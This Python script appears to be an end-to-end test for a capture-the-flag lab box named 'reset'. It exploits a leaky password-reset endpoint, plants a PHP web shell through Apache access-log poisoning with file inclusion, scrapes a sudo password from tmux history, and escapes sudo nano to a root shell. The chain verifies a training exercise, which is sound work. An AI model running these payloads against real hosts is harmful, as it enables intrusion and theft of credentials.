#!/usr/bin/env python3
import http.cookiejar
import json
import os
import re
import shlex
import subprocess
import time
import urllib.parse
import urllib.request
from pathlib import Path

import pexpect

BASE = os.environ.get("RESET_BASE_URL", "http://reset")
ROOT = Path(__file__).resolve().parent
FLAGS = json.loads((ROOT / "flags.json").read_text(encoding="utf-8"))["flags"]
cookies = http.cookiejar.CookieJar()
client = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cookies))


def request(path="/", data=None, headers=None):
    body = urllib.parse.urlencode(data).encode() if data is not None else None
    req = urllib.request.Request(BASE + path, data=body, headers=headers or {})
    with client.open(req, timeout=12) as response:
        return response.read().decode("utf-8", "replace")


def require(condition, message):
    if not condition:
        raise AssertionError(message)


login_page = request("/")
require("Admin Login" in login_page, "Admin Login page did not load")
reset = json.loads(request("/reset_password.php", {"username": "admin"}))
password = reset.get("new_password", "")
require(re.fullmatch(r"[0-9a-f]{8}", password) is not None,
        "reset endpoint did not disclose an eight-character hexadecimal password")
require(bool(reset.get("timestamp")), "reset endpoint omitted its timestamp")

dashboard = request("/index.php", {"username": "admin", "password": password})
if "Admin Dashboard" not in dashboard:
    dashboard = request("/dashboard.php")
require("Admin Dashboard" in dashboard, "recovered password did not authenticate")
require(FLAGS["web"] in dashboard, "dashboard did not expose the teaching Web Flag")

php_payload = "<?php echo shell_exec($_REQUEST['cmd']); ?>"
request("/", headers={"User-Agent": "Reset-E2E " + php_payload})
whoami = request("/dashboard.php", {
    "file": "/var/log/apache2/access.log",
    "cmd": "whoami"
})
require("www-data" in whoami, "access-log include did not execute as www-data")

user_result = request("/dashboard.php", {
    "file": "/var/log/apache2/access.log",
    "cmd": "cat /home/sadm/user.txt"
})
require(FLAGS["user"] in user_result, "www-data could not read the exact User Flag")

root_probe = request("/dashboard.php", {
    "file": "/var/log/apache2/access.log",
    "cmd": "cat /root/root_279e22f8.txt 2>&1"
})
require("Permission denied" in root_probe and FLAGS["root"] not in root_probe,
        "www-data crossed the Root Flag permission boundary")

local_user = subprocess.run(
    ["id", "sadm"], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL
)
require(local_user.returncode == 0, "attacker image is missing its local sadm account")

env = os.environ.copy()
env.update({"TERM": "xterm", "HOME": "/home/sadm", "USER": "sadm", "LOGNAME": "sadm"})
child = pexpect.spawn(
    "su -s /bin/bash -c 'rlogin -p 513 -l sadm reset' sadm",
    encoding="utf-8",
    timeout=30,
    env=env
)
try:
    prompt = r"sadm@reset:[^\r\n]*[$#] "
    result = child.expect([prompt, r"Password:", r"Permission denied", pexpect.EOF, pexpect.TIMEOUT])
    if result != 0:
        before = child.before[-1200:] if isinstance(child.before, str) else repr(child.before)
        after = str(child.after)
        raise AssertionError(
            f"trusted rlogin did not provide a passwordless sadm shell "
            f"(expect_index={result}, before={before!r}, after={after!r})"
        )

    # The original piped sudo command exits Nano with "Too many errors
    # from stdin". The password remains visible in the tmux pane history.
    child.sendline(
        "tmux display-message -p -t sadm_session '#{pane_current_command}'"
    )
    child.expect(prompt, timeout=12)
    pane_command = child.before
    require(
        re.search(r"\b(bash|sh)\b", pane_command) is not None,
        f"tmux did not return to the sadm shell after piped Nano exited: {pane_command[-500:]!r}"
    )

    child.sendline(
        "tmux capture-pane -p -S -1000 -t sadm_session; "
        "printf '\\n__RESET_TMUX_CAPTURE_END__\\n'"
    )
    child.expect(r"__RESET_TMUX_CAPTURE_END__", timeout=12)
    pane = child.before
    child.expect(prompt)
    pane_text = re.sub(r"\s+", " ", pane.replace("\\x00", " "))
    match = re.search(
        r"echo\s+['\"]?([A-Za-z0-9]+)['\"]?\s+\|\s+sudo\s+-S\s+nano\s+/etc/firewall\.sh",
        pane_text
    )
    if match is None:
        diagnostic_lines = [
            re.sub(r"(echo\s+)[A-Za-z0-9]+", r"\1[REDACTED]", line)
            for line in pane.splitlines()
            if any(marker in line for marker in ("echo", "sudo", "nano", "sadm_session"))
        ]
        raise AssertionError(
            "tmux scrollback did not expose the sudo nano password; "
            f"pane markers: {diagnostic_lines[-20:]!r}"
        )
    sadm_password = match.group(1)

    # Verify the recovered credential and the original sudo policy.
    child.sendline("sudo -l")
    result = child.expect([r"\[sudo\] password for sadm:", prompt, pexpect.EOF, pexpect.TIMEOUT], timeout=12)
    if result == 0:
        child.sendline(sadm_password)
        child.expect(prompt, timeout=12)
    elif result != 1:
        raise AssertionError(f"sudo -l did not return a prompt (expect_index={result}, output={child.before[-800:]!r})")
    sudo_output = child.before
    require("nano /etc/firewall.sh" in sudo_output, "recovered sadm password did not authorize nano /etc/firewall.sh")
    require("use_pty" in sudo_output, "sudo policy does not match the original use_pty configuration")

    def tmux_send(text):
        child.sendline(
            "tmux send-keys -t sadm_session "
            + shlex.quote(text)
            + " C-m"
        )
        child.expect(prompt, timeout=12)

    def tmux_capture():
        child.sendline("tmux capture-pane -p -S -1000 -t sadm_session")
        child.expect(prompt, timeout=12)
        return child.before

    # 0xdf attaches to sadm_session before running sudo nano. Keep Nano in
    # that same tmux PTY so its Execute Command shell inherits the real TTY.
    tmux_send("sudo /usr/bin/nano /etc/firewall.sh")
    nano_open = False
    for _ in range(30):
        pane = tmux_capture()
        if "GNU nano" in pane and "/etc/firewall.sh" in pane:
            nano_open = True
            break
        if re.search(r"password for sadm:", pane, re.IGNORECASE):
            tmux_send(sadm_password)
        time.sleep(0.2)
    require(nano_open, f"sudo nano did not open inside sadm_session: {pane[-1200:]!r}")

    # Nano's main-screen Execute shortcut is Ctrl+T.
    child.sendline("tmux send-keys -t sadm_session C-t")
    child.expect(prompt, timeout=12)
    command_prompt = False
    for _ in range(20):
        pane = tmux_capture()
        if "Command to execute:" in pane:
            command_prompt = True
            break
        time.sleep(0.2)
    require(command_prompt, "Nano Ctrl+T did not open the Execute Command prompt in tmux")

    tmux_send("reset; bash 1>&0 2>&0")
    shell_ready = False
    for _ in range(30):
        child.sendline("tmux display-message -p -t sadm_session '#{pane_current_command}'")
        child.expect(prompt, timeout=12)
        command = [line.strip() for line in child.before.splitlines() if line.strip()]
        if command and command[-1] in ("bash", "sh"):
            shell_ready = True
            break
        time.sleep(0.2)
    require(shell_ready, f"Nano command execution did not leave a shell in sadm_session: {command[-5:]!r}")

    root_probe = (
        "printf '__RESET_ROOT_UID__'; id -u; "
        "printf '__RESET_ROOT_FLAG__'; cat /root/root_279e22f8.txt; "
        "printf '__RESET_ROOT_E2E_END__'"
    )
    tmux_send(root_probe)
    # Original Nano escape: Ctrl+R -> Ctrl+X.
    child.sendline("tmux send-keys -t sadm_session C-r")
    child.expect(prompt, timeout=12)

    read_file_prompt = False
    for _ in range(20):
        pane = tmux_capture()
        if "File to insert" in pane:
            read_file_prompt = True
            break
        time.sleep(0.2)

    require(read_file_prompt, "Nano Ctrl+R failed")

    child.sendline("tmux send-keys -t sadm_session C-x")
    child.expect(prompt, timeout=12)

    command_prompt = False
    for _ in range(20):
        pane = tmux_capture()
        if "Command to execute:" in pane:
            command_prompt = True
            break
        time.sleep(0.2)

    require(command_prompt, "Nano Ctrl+X failed")

    tmux_send("reset; sh 1>&0 2>&0")
    time.sleep(0.5)

    root_probe = (
        "printf '__RESET_ROOT_UID__'; id -u; "
        "printf '__RESET_ROOT_FLAG__'; cat /root/root_279e22f8.txt; "
        "printf '__RESET_ROOT_E2E_END__'"
    )

    tmux_send(root_probe)

    root_verified = False
    pane = ""

    for _ in range(30):
        pane = tmux_capture()
        if "__RESET_ROOT_E2E_END__" in pane:
            root_verified = (
                "__RESET_ROOT_UID__0" in pane
                and FLAGS["root"] in pane
            )
            break
        time.sleep(0.2)

    safe_pane = re.sub(
        r"(echo\s+)[A-Za-z0-9]+",
        r"\1[REDACTED]",
        pane[-1600:]
    )

    require(root_verified, f"Root verification failed: {safe_pane!r}")

finally:
    try:
        child.close(force=True)
    except Exception:
        pass

print("PASS: password reset -> admin dashboard/Web Flag -> access-log LFI/RCE -> www-data/User Flag -> trusted rlogin -> tmux password -> sudo nano command execution -> Root Flag.")
